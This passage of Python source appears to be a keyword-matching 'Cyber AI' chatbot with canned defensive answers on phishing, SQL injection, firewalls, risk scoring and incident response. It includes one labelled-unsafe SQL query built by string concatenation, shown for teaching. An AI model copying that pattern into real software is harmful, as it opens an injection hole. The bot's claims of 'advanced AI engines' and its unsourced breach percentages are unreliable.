→ Will move to other workstations
→ Will target servers

**If attacker has domain admin:**
→ Will access Domain Controller
→ Will create persistence (Golden Ticket)
→ Will access all systems

---

**🚨 PREDICTIVE ALERTS:**

```
If: User logs in at unusual time
And: Runs discovery commands
And: Accesses sensitive files
Then: PREDICT - Insider threat or compromised account
Action: Alert, increase monitoring, prepare containment
```

---

**🛡️ PREDICTIVE DEFENSE ACTIONS:**

1. Block predicted next step
2. Increase monitoring on likely targets
3. Deploy honeypots in predicted path
4. Alert on predicted IOCs
5. Prepare containment procedures

**🔮 Predict → Prepare → Prevent!**"""

        # === AUTOMATED DEFENSE ===
        if any(phrase in query_lower for phrase in ['automated defense', 'auto defense', 'automatic response', 'defensive action', 'soar', 'automated response']):
            return """🤖 **Automated Defensive Actions**

**What is Automated Defense?**
AI-driven security responses that automatically detect and respond to threats without human intervention.

---

**🛡️ AUTOMATED RESPONSE ACTIONS:**

**1. Malicious Traffic Blocking** 🚫
```
Trigger: Known malicious IP/domain detected
Actions:
├── Block at firewall
├── Update DNS blackhole
├── Alert security team
└── Log for investigation
```

**2. Suspicious Process Termination** ⚡
```
Trigger: Process matches threat indicators
Actions:
├── Terminate process
├── Capture memory dump
├── Isolate endpoint
└── Alert for investigation
```

**3. Dynamic Firewall Rules** 🔥
```
Trigger: Anomalous traffic pattern
Actions:
├── Apply temporary block rule
├── Rate limit connections
├── Enable enhanced logging
└── Notify administrator
```

**4. Endpoint Isolation** 🔒
```
Trigger: Active compromise detected
Actions:
├── Remove from network
├── Block all connections except security
├── Preserve evidence
└── Alert incident response
```

**5. Credential Revocation** 🔑
```
Trigger: Credential theft detected
Actions:
├── Force password reset
├── Revoke active sessions
├── Disable account temporarily
└── Alert user and admin
```

**6. Honeypot Deployment** 🍯
```
Trigger: Reconnaissance detected
Actions:
├── Activate decoy systems
├── Monitor attacker behavior
├── Gather threat intelligence
└── Waste attacker time
```

---

**📊 THREAT LEVEL RESPONSE:**

| Level | Indicators | Response |
|-------|------------|----------|
| LOW | Single failed login | Log, monitor |
| MEDIUM | Multiple failures | Alert, increase monitoring |
| HIGH | Attack pattern | Block source, alert SOC |
| CRITICAL | Active exploitation | Isolate, block, respond |

---

**⚡ SOAR (Security Orchestration, Automation, Response):**

- Automate repetitive tasks
- Orchestrate tool integration
- Respond in seconds, not hours
- Free analysts for complex work

**🤖 Automate → Accelerate → Defend!**"""

        # === RISK SCORING ===
        if any(phrase in query_lower for phrase in ['risk score', 'risk scoring', 'threat score', 'risk calculation', 'risk assessment']):
            return """📊 **Risk Scoring - Threat Prioritization**

**What is Risk Scoring?**
Quantifying security threats to prioritize response efforts effectively.

---

**🎯 RISK SCORE COMPONENTS:**

| Factor | Weight | Description |
|--------|--------|-------------|
| Asset Value | 30% | Criticality of target system |
| Threat Likelihood | 25% | Probability of attack |
| Vulnerability Level | 25% | Existing weaknesses |
| Impact Potential | 20% | Damage if compromised |

---

**📈 RISK CALCULATION:**

```
Risk Score = (Asset Value × 0.3) + 
             (Threat Likelihood × 0.25) + 
             (Vulnerability Level × 0.25) + 
             (Impact Potential × 0.2)

Score Range: 0-100
```

**Score Interpretation:**
| Range | Level | Action |
|-------|-------|--------|
| 0-25 | Low | Monitor |
| 26-50 | Medium | Investigate |
| 51-75 | High | Respond |
| 76-100 | Critical | Immediate action |

---

**⚡ DYNAMIC RISK ADJUSTMENT:**

**Increase Score When:**
- Failed login attempts detected (+10)
- Unusual process execution (+15)
- Lateral movement indicators (+25)
- Credential access attempts (+30)
- Data exfiltration patterns (+40)

**Decrease Score When:**
- Time passes without activity (-5/hour)
- Incident resolved (-20)
- Legitimate activity confirmed (-15)

---

**🎯 PRIORITIZATION MATRIX:**

```
HIGH IMPACT + HIGH LIKELIHOOD = CRITICAL
HIGH IMPACT + LOW LIKELIHOOD = HIGH
LOW IMPACT + HIGH LIKELIHOOD = MEDIUM
LOW IMPACT + LOW LIKELIHOOD = LOW
```

**📊 Score → Prioritize → Respond!**"""

        # === WEAK POINTS / VULNERABILITIES ===
        if any(phrase in query_lower for phrase in ['weak point', 'weakness', 'vulnerable point', 'attack surface', 'security gap']):
            return """🎯 **Security Weak Points - Where Attackers Strike**

**What are Weak Points?**
Vulnerabilities and gaps that attackers exploit to gain access or cause damage.

---

**📊 COMMON WEAK POINTS:**

**1. Human Element (60% of breaches)** 👤
- Phishing susceptibility
- Password reuse
- Security awareness gaps
- Social engineering

**2. Unpatched Systems (35% of breaches)** 🔧
- Known vulnerabilities
- Legacy systems
- Delayed patch deployment
- End-of-life software

**3. Misconfigurations (30% of breaches)** ⚙️
- Cloud misconfigurations
- Default credentials
- Overly permissive access
- Exposed services

**4. Third-Party Access (25% of breaches)** 🔗
- Vendor access
- Supply chain
- Contractor accounts
- Partner connections

**5. Network Segmentation (20% of breaches)** 🌐
- Flat networks
- Unrestricted lateral movement
- No internal firewalls
- Workstation-to-workstation access

---

**🔍 ATTACKER TARGETING PRIORITY:**

```
1. Exposed services (RDP, VPN, web apps)
2. Default/weak credentials
3. Unpatched vulnerabilities
4. Phishing if other methods fail
5. Supply chain if well-defended
```

---

**🛡️ STRENGTHENING WEAK POINTS:**

| Weak Point | Defense |
|------------|---------|
| Human | Security training, phishing simulations |
| Unpatched | Automated patching, vulnerability scanning |
| Misconfiguration | Security baselines, audits |
| Third-party | Vendor risk management, least privilege |
| Network | Segmentation, Zero Trust |

**🎯 Find Weak Points → Fix Before Attackers Exploit!**"""

        # === DEFENSE IN DEPTH ===
        if any(phrase in query_lower for phrase in ['defense in depth', 'layered security', 'multi layer', 'security layers']):
            return """🛡️ **Defense in Depth - Multi-Layer Security**

**What is Defense in Depth?**
Multiple security layers so if one fails, others still protect. Attackers must bypass ALL layers to succeed.

---

**📊 SECURITY LAYERS:**

```
┌────────────────────────────────────────┐
│        DEFENSE IN DEPTH                │
├────────────────────────────────────────┤
│                                        │
│  Layer 1: PERIMETER                    │
│  ├── Firewall                          │
│  ├── IDS/IPS                           │
│  ├── WAF                               │
│  └── DDoS Protection                   │
│                                        │
│  Layer 2: NETWORK                      │
│  ├── Network Segmentation              │
│  ├── VLANs                             │
│  ├── Internal Firewalls                │
│  └── Zero Trust Architecture           │
│                                        │
│  Layer 3: ENDPOINT                     │
│  ├── EDR                               │
│  ├── Antivirus                         │
│  ├── Host Firewall                     │
│  └── Application Whitelisting          │
│                                        │
│  Layer 4: APPLICATION                  │
│  ├── Input Validation                  │
│  ├── Authentication                    │
│  ├── Encryption                        │
│  └── Secure Coding                     │
│                                        │
│  Layer 5: DATA                         │
│  ├── Encryption at Rest                │
│  ├── DLP                               │
│  ├── Access Controls                   │
│  └── Backup Protection                 │
│                                        │
│  Layer 6: HUMAN                        │
│  ├── Security Training                 │
│  ├── Phishing Simulations              │
│  ├── Security Policies                 │
│  └── Incident Reporting                │
│                                        │
└────────────────────────────────────────┘
```

---

**🎯 WHY MULTIPLE LAYERS?**

- No single solution is perfect
- Attackers find ways around one layer
- Each layer adds protection
- Buys time to detect and respond
- Increases attacker cost and effort

---

**📊 LAYER FAILURE SCENARIOS:**

| If This Fails | These Still Protect |
|---------------|---------------------|
| Firewall | EDR, Network Segmentation |
| Phishing gets through | Endpoint, Application controls |
| Credentials stolen | MFA, Least Privilege |
| Malware runs | Network monitoring, SIEM |

**🛡️ Multiple Layers = Maximum Protection!**"""
        
        # === PHISHING ===
        if 'phishing' in query_lower:
            return """Phishing is a social engineering attack where attackers impersonate legitimate entities to steal sensitive information like credentials, credit card numbers, or personal data.

**Common Types:**
- Email phishing (mass emails)
- Spear phishing (targeted attacks)
- Whaling (targeting executives)
- Smishing (SMS phishing)
- Vishing (voice phishing)

**Detection Methods:**
- Check sender email addresses carefully
- Look for suspicious URLs (hover before clicking)
- Verify unexpected requests through alternate channels
- Watch for urgent/threatening language
- Check for spelling/grammar errors

**Prevention:**
- Implement email filtering and SPF/DKIM/DMARC
- Use multi-factor authentication (MFA)
- Conduct security awareness training
- Deploy anti-phishing tools
- Report suspicious emails"""

        # === GREETINGS ===
        elif any(word in query_lower for word in ['hello', 'hi', 'hey', 'greetings', 'how are you', 'kaisay ho', 'kaise ho']) and 'phishing' not in query_lower:
            greetings = [
                "Hello! I'm Cyber AI, your advanced cybersecurity intelligence assistant. I'm functioning at optimal capacity and ready to help with any security analysis, threat detection, or IT challenges you have!",
                "Hi there! Cyber AI here - all systems are online and ready. Whether you need security analysis, threat hunting, or predictive insights, I'm here to assist!",
                "Greetings! I'm doing excellent - all my AI engines are running smoothly. How can I help secure your systems today?"
            ]
            return random.choice(greetings)
        
        # === CAPABILITIES ===
        elif any(phrase in query_lower for phrase in ['what can you do', 'what do you do', 'your capabilities', 'help me', 'how can you help']):
            return """**Cyber AI - Cybersecurity Intelligence Assistant**

I'm an advanced AI providing comprehensive cybersecurity support:

**🛡️ Security Analysis:**
- Threat detection & analysis
- Vulnerability assessment
- Risk evaluation
- Security audit support

**🎯 Attack & Defense:**
- Phishing detection & prevention
- SQL Injection mitigation
- XSS (Cross-Site Scripting) protection
- Firewall configuration & hardening
- Penetration testing guidance

**📊 Intelligence & Monitoring:**
- Threat intelligence analysis
- Network traffic analysis
- Malware analysis
- Incident response planning

**🚀 Specialized Topics:**
- Web application security
- Network security (firewalls, IDS/IPS)
- Cryptography & encryption
- Access control & authentication
- Compliance (GDPR, PCI-DSS, etc.)

Ask me anything about cybersecurity!"""

        # === RANSOMWARE ===
        elif 'ransomware' in query_lower:
            return """**Ransomware - Comprehensive Guide:**

Ransomware is malicious software that encrypts victim's data and demands payment for decryption keys.

**How Ransomware Works:**
1. Initial infection (phishing, exploit, RDP brute-force)
2. Silent spread across network
3. Data encryption with strong algorithms
4. Ransom note displayed
5. Payment demanded (usually cryptocurrency)

**Prevention:**
- **Regular Backups** (3-2-1 rule: 3 copies, 2 different media, 1 offsite)
- **Patch Management** - Keep all systems updated
- **Email Security** - Filter attachments, anti-phishing
- **Network Segmentation** - Limit lateral movement
- **Endpoint Protection** - EDR/XDR solutions
- **Least Privilege** - Restrict user permissions
- **MFA** - Multi-factor authentication everywhere

**Response Plan:**
1. Isolate infected systems immediately
2. Don't pay ransom (no guarantee of decryption)
3. Report to authorities
4. Restore from backups
5. Investigate root cause"""

        # === SQL INJECTION ===
        elif any(word in query_lower for word in ['sql injection', 'sqli', 'sql inject']):
            return """SQL Injection (SQLi) is a code injection attack that exploits vulnerabilities in database-driven applications.

**How it Works:**
Attackers insert malicious SQL code into input fields to manipulate database queries, potentially:
- Bypassing authentication
- Accessing sensitive data
- Modifying/deleting data
- Executing admin operations

**Prevention Strategies:**
1. **Use Parameterized Queries/Prepared Statements**
2. **Input Validation** - Whitelist allowed characters
3. **Least Privilege** - Database accounts with minimal permissions
4. **WAF (Web Application Firewall)** - Filter malicious requests
5. **ORM Frameworks** - Object-Relational Mapping tools
6. **Regular Security Audits** - Code reviews and penetration testing
7. **Error Handling** - Don't expose database errors to users

**Example Safe Code (Python):**
```python
# UNSAFE
cursor.execute("SELECT * FROM users WHERE id = " + user_input)

# SAFE
cursor.execute("SELECT * FROM users WHERE id = ?", (user_input,))
```"""

        # === XSS ===
        elif 'xss' in query_lower or 'cross-site scripting' in query_lower or 'cross site scripting' in query_lower:
            return """Cross-Site Scripting (XSS) allows attackers to inject malicious scripts into web pages viewed by other users.

**Types:**
1. **Stored XSS** - Malicious script stored in database
2. **Reflected XSS** - Script in URL parameters/forms
3. **DOM-based XSS** - Client-side script manipulation

**Impact:**
- Session hijacking (cookie theft)
- Credential theft
- Page defacement
- Malware distribution
- Phishing attacks

**Prevention:**
- **Input Validation** - Sanitize all user input
- **Output Encoding** - Encode data before rendering
- **Content Security Policy (CSP)** - Restrict script sources
- **HTTPOnly Cookies** - Prevent JavaScript access
- **X-XSS-Protection Header**
- **Framework Security Features** - Use built-in protections"""

        # === FIREWALL SECURITY ===
        elif 'firewall' in query_lower and any(word in query_lower for word in ['secure', 'protect', 'harden', 'configure', 'setup', 'iptable', 'iptables']):
            return """**Firewall Security Best Practices:**

**1. Configuration Hardening:**
- Implement default-deny policy (block all, allow specific)
- Regular rule audits and cleanup
- Document all firewall rules
- Use rule groups/zones for organization
- Enable logging for denied connections

**2. IPTables Specific Security:**
```bash
# Default policies (drop all)
iptables -P INPUT DROP
iptables -P FORWARD DROP
iptables -P OUTPUT ACCEPT

# Allow established connections
iptables -A INPUT -m state --state ESTABLISHED,RELATED -j ACCEPT

# Allow loopback
iptables -A INPUT -i lo -j ACCEPT

# Rate limiting (DDoS protection)
iptables -A INPUT -p tcp --dport 22 -m state --state NEW -m recent --set
iptables -A INPUT -p tcp --dport 22 -m state --state NEW -m recent --update --seconds 60 --hitcount 4 -j DROP
```

**3. Advanced Protection:**
- Implement Intrusion Prevention (IPS)
- Enable SYN flood protection
- Block spoofed addresses
- Geo-blocking for unnecessary regions"""

        # === DDoS ===
        elif any(word in query_lower for word in ['ddos', 'dos', 'denial of service', 'denial-of-service']):
            return """**DDoS (Distributed Denial of Service) Attacks:**

**How DDoS Works:**
Attackers overwhelm target systems with massive traffic from multiple sources (botnets), making services unavailable.

**Common Types:**
1. **Volume-based** - UDP/ICMP floods
2. **Protocol-based** - SYN floods, fragmented packets
3. **Application-layer** - HTTP floods, Slowloris

**Mitigation:**
- **CDN/DDoS Protection** - Cloudflare, Akamai, AWS Shield
- **Rate Limiting** - Limit requests per IP
- **Traffic Filtering** - Block malicious patterns
- **Load Balancing** - Distribute traffic
- **Blackhole Routing** - Drop attack traffic"""

        # === MALWARE ===
        elif 'malware' in query_lower:
            return """**Malware Analysis & Protection:**

**Types of Malware:**
- **Viruses** - Self-replicating code
- **Worms** - Network-spreading malware
- **Trojans** - Disguised malicious software
- **Ransomware** - Data encryption for ransom
- **Spyware** - Information theft
- **Rootkits** - Hidden system access
- **Keyloggers** - Keystroke recording
- **Adware** - Unwanted advertisements
- **Cryptominers** - Unauthorized cryptocurrency mining

**Detection Methods:**
- Signature-based detection (antivirus)
- Heuristic analysis (behavior patterns)
- Sandboxing (isolated execution)
- Network traffic analysis

**Protection Strategies:**
- Keep systems/software updated
- Use endpoint protection (EDR/XDR)
- Email filtering and scanning
- User awareness training
- Regular backups (offline/immutable)"""

        # === ENCRYPTION ===
        elif any(word in query_lower for word in ['encryption', 'decrypt', 'crypto', 'aes', 'rsa']):
            return """**Encryption & Cryptography:**

**Symmetric Encryption:**
Same key for encryption/decryption
- **AES** (Advanced Encryption Standard) - Industry standard
- Use cases: File encryption, disk encryption, VPNs

**Asymmetric Encryption:**
Public key (encrypt) + Private key (decrypt)
- **RSA** - Widely used, key exchange
- **ECC** (Elliptic Curve) - Smaller keys, same security
- Use cases: HTTPS, email encryption, digital signatures

**Best Practices:**
- Use AES-256 for data at rest
- TLS 1.3 for data in transit
- Never roll your own crypto
- Proper key management
- Rotate keys regularly
- Store keys securely (HSM/KMS)"""

        # === PASSWORD SECURITY ===
        elif any(word in query_lower for word in ['password', 'credential', 'authentication', 'mfa', 'multi-factor']):
            return """**Password & Authentication Security:**

**Strong Password Requirements:**
- Minimum 12-16 characters
- Mix of uppercase, lowercase, numbers, symbols
- No dictionary words or personal info
- Unique for each account

**Multi-Factor Authentication (MFA):**
- **Something you know** - Password
- **Something you have** - Phone, hardware token
- **Something you are** - Biometrics

**Best Practices:**
- Use password manager (1Password, Bitwarden, LastPass)
- Enable MFA everywhere possible
- Don't reuse passwords across services
- Change default credentials immediately
- Implement account lockout policies
- Use strong password hashing (bcrypt, Argon2)"""

        # === WEB SECURITY ===
        elif any(word in query_lower for word in ['secure web', 'web security', 'application security', 'secure website', 'web app']):
            return """**Web Application Security Best Practices:**

**1. Input Validation & Sanitization**
- Validate all inputs (client & server-side)
- Use whitelisting over blacklisting
- Escape special characters

**2. Authentication & Authorization**
- Implement multi-factor authentication (MFA)
- Strong password policies
- Secure session management
- JWT token security

**3. Data Protection**
- Use HTTPS/TLS everywhere
- Encrypt sensitive data at rest
- Secure cookie attributes (HttpOnly, Secure, SameSite)

**4. Vulnerability Prevention**
- Protect against SQL injection (parameterized queries)
- Prevent XSS attacks (input sanitization, CSP)
- CSRF tokens for state-changing operations
- Secure file uploads (type validation, size limits)

**5. Infrastructure Security**
- Keep software/dependencies updated
- Web Application Firewall (WAF)
- Regular security audits and penetration testing
- Rate limiting and DDoS protection"""

        # === VPN ===
        elif 'vpn' in query_lower or 'virtual private network' in query_lower:
            return """**VPN (Virtual Private Network) Security:**

**What is VPN:**
Encrypted tunnel that protects internet traffic and hides IP address.

**VPN Benefits:**
- Encrypted data transmission
- IP address masking
- Bypass geo-restrictions
- Secure remote access
- Protection on public Wi-Fi

**VPN Protocols:**
- **WireGuard** - Modern, fast, secure (recommended)
- **OpenVPN** - Open-source, highly secure
- **IKEv2/IPSec** - Fast, stable, mobile-friendly
- Avoid PPTP (outdated, insecure)

**Security Considerations:**
- Choose reputable VPN providers (no logs policy)
- Enable kill switch (stops traffic if VPN disconnects)
- Use strong encryption (AES-256)
- Verify DNS leak protection
- Split tunneling for selective routing"""

        # === ZERO DAY ===
        elif 'zero' in query_lower and 'day' in query_lower:
            return """**Zero-Day Vulnerabilities:**

**Definition:**
Security flaws unknown to vendor with no patch available. Attackers exploit before developers can fix.

**Why Dangerous:**
- No existing security updates
- Detection tools may not recognize attacks
- Often used in targeted attacks (APTs)
- High-value targets (governments, corporations)

**Protection Strategies:**
- **Defense in Depth** - Multiple security layers
- **Behavioral Detection** - Identify suspicious activity patterns
- **Application Whitelisting** - Only allow known-good software
- **Network Segmentation** - Limit damage if compromised
- **Virtual Patching** - WAF/IPS rules as temporary fix
- **Threat Intelligence** - Monitor for emerging threats

**Response Plan:**
1. Isolate affected systems immediately
2. Collect forensic evidence
3. Apply vendor patches when available
4. Implement compensating controls
5. Update incident response procedures"""

        # === SIEM ===
        elif 'siem' in query_lower or 'security information and event management' in query_lower:
            return """**SIEM (Security Information and Event Management):**

**What is SIEM:**
Centralized platform that collects, analyzes, and correlates security events from across your infrastructure.

**Key Functions:**
- Log aggregation and centralization
- Real-time event correlation
- Threat detection and alerting
- Compliance reporting
- Incident investigation

**Popular SIEM Solutions:**
- Splunk Enterprise Security
- IBM QRadar
- LogRhythm
- Elastic Security (ELK Stack)
- Microsoft Sentinel

**Use Cases:**
- Detecting security incidents
- Compliance auditing
- Forensic analysis
- Threat hunting
- Performance monitoring"""

        # === INCIDENT RESPONSE ===
        elif any(word in query_lower for word in ['incident response', 'incident handling', 'breach response']):
            return """**Incident Response Framework:**

**NIST Incident Response Lifecycle:**

**1. Preparation**
- Develop IR plan and playbooks
- Train incident response team
- Deploy monitoring tools
- Establish communication channels

**2. Detection & Analysis**
- Monitor for security events
- Analyze alerts and logs
- Determine incident scope
- Classify incident severity

**3. Containment**
- Short-term: Isolate affected systems
- Long-term: Apply patches, rebuild systems
- Preserve evidence for investigation

**4. Eradication**
- Remove malware/threats
- Close attack vectors
- Patch vulnerabilities

**5. Recovery**
- Restore systems from clean backups
- Verify system integrity
- Monitor for reinfection

**6. Lessons Learned**
- Document incident details
- Review response effectiveness
- Update procedures and controls"""

        # === SOCIAL ENGINEERING ===
        elif any(word in query_lower for word in ['social engineering', 'social engineer']):
            return """**Social Engineering Attacks:**

**Definition:**
Psychological manipulation to trick people into divulging confidential information or performing actions.

**Common Techniques:**
- **Phishing** - Fraudulent emails/messages
- **Pretexting** - Creating fake scenarios
- **Baiting** - Offering something enticing
- **Quid Pro Quo** - Promise of service/benefit
- **Tailgating** - Following authorized person
- **Vishing** - Voice phishing (phone calls)
- **Smishing** - SMS phishing

**Defense Strategies:**
- Security awareness training
- Verify requests through alternate channels
- Don't share sensitive information
- Be skeptical of urgent requests
- Report suspicious activity
- Implement verification procedures"""

        # === API SECURITY ===
        elif 'api' in query_lower and any(word in query_lower for word in ['security', 'secure', 'protect']):
            return """**API Security Best Practices:**

**1. Authentication & Authorization**
- Use OAuth 2.0 / OpenID Connect
- Implement API keys properly
- JWT (JSON Web Tokens) for stateless auth
- Role-based access control (RBAC)

**2. Data Protection**
- Always use HTTPS/TLS
- Encrypt sensitive data
- Validate input/output
- Don't expose sensitive data in URLs

**3. Rate Limiting & Throttling**
- Prevent abuse and DDoS
- Implement per-user/IP limits
- Use API gateways

**4. Security Headers**
- CORS (Cross-Origin Resource Sharing)
- Content Security Policy
- X-Frame-Options

**5. Monitoring & Logging**
- Log all API requests
- Monitor for anomalies
- Implement alerting
- Regular security audits"""

        # === PENETRATION TESTING ===
        elif any(word in query_lower for word in ['penetration test', 'pentest', 'pen test', 'pentesting']):
            return """**Penetration Testing Overview:**

**Phases:**
1. **Reconnaissance** - Information gathering (OSINT)
2. **Scanning** - Port/service discovery (Nmap)
3. **Enumeration** - Detailed system information
4. **Exploitation** - Attempting attacks (Metasploit)
5. **Post-Exploitation** - Privilege escalation, lateral movement
6. **Reporting** - Documenting findings and recommendations

**Testing Types:**
- **Black Box** - No prior knowledge (external attacker view)
- **White Box** - Full system knowledge (internal view)
- **Gray Box** - Partial knowledge (hybrid approach)

**Common Tools:**
- **Nmap** - Network scanning
- **Metasploit** - Exploitation framework
- **Burp Suite** - Web application testing
- **Wireshark** - Packet analysis
- **John the Ripper** - Password cracking
- **SQLmap** - SQL injection testing

**Compliance Standards:**
- PTES (Penetration Testing Execution Standard)
- OWASP Testing Guide
- PCI DSS requirement 11.3"""

        # === SECURITY QUERY FALLBACK ===
        elif any(word in query_lower for word in ['threat', 'attack', 'vulnerability', 'security', 'hack', 'cyber', 'breach']):
            return f"""🔍 **Security Query Received: "{query}"**

I can provide detailed guidance on many security topics:

**🎯 Common Attacks:**
• Phishing - Social engineering via fake emails
• Ransomware - Data encryption for ransom
• Malware - Viruses, trojans, worms
• DDoS - Overwhelming servers with traffic
• SQL Injection - Database manipulation attacks

**🛡️ Defense Topics:**
• Firewall configuration & security
• VPN setup and protection
• Password & authentication best practices
• Encryption & data protection
• Network security hardening

**📚 Ask specific questions like:**
- "What is phishing and how to prevent it?"
- "How does ransomware work?"
- "Best practices for password security"
- "How to configure a secure firewall?"

**What would you like to know more about?**"""
        
        # === INTELLIGENT FALLBACK ===
        else:
            # Try to give helpful response based on keywords
            keywords_found = []
            topics_map = {
                'virus': 'malware protection',
                'trojan': 'malware protection', 
                'worm': 'malware protection',
                'spam': 'email security',
                'email': 'email security and phishing',
                'network': 'network security',
                'wifi': 'wireless security',
                'website': 'web application security',
                'app': 'application security',
                'data': 'data protection and encryption',
                'privacy': 'data privacy',
                'login': 'authentication security',
                'account': 'account security',
                'safe': 'security best practices',
                'protect': 'protection strategies'
            }
            
            for keyword, topic in topics_map.items():
                if keyword in query_lower:
                    keywords_found.append(topic)
            
            if keywords_found:
                topics = ', '.join(set(keywords_found))
                return f"""🤔 **I understand you're asking about: "{query}"**

This seems related to: **{topics}**

**Here's what I can help with:**

**🔐 For Security Questions, try asking:**
- "What is [topic]?" - Get definition and explanation
- "How to prevent [attack]?" - Get protection strategies  
- "Best practices for [security area]?" - Get recommendations

**💡 Example Questions:**
• "What is phishing?"
• "How to prevent ransomware?"
• "Best practices for password security"
• "What is SQL injection?"
• "How to secure a network?"
• "Types of cyber attacks"

**I'm here to help with all your cybersecurity questions!** 🛡️"""
            
            # General fallback
            return f"""👋 **Hello! I received your query: "{query}"**

I'm **Cyber AI** - your cybersecurity intelligence assistant!

**🎯 I can help you with:**

**Security Concepts:**
• "What is cybersecurity?"
• "Types of cyber attacks"
• "What is hacking?"

**Specific Attacks:**
• "What is phishing?"
• "What is ransomware?"
• "What is SQL injection?"
• "What is DDoS attack?"

**Protection:**
• "How to stay safe online?"
• "Security tips"
• "Best practices for passwords"

**Advanced Topics:**
• "Firewall security"
• "Penetration testing"
• "Encryption explained"

**💬 Try asking me something specific!**

Examples:
- "What is phishing and how to prevent it?"
- "Tell me about ransomware protection"
- "What are the types of cyber attacks?"

**I'm ready to help! 🔒**"""
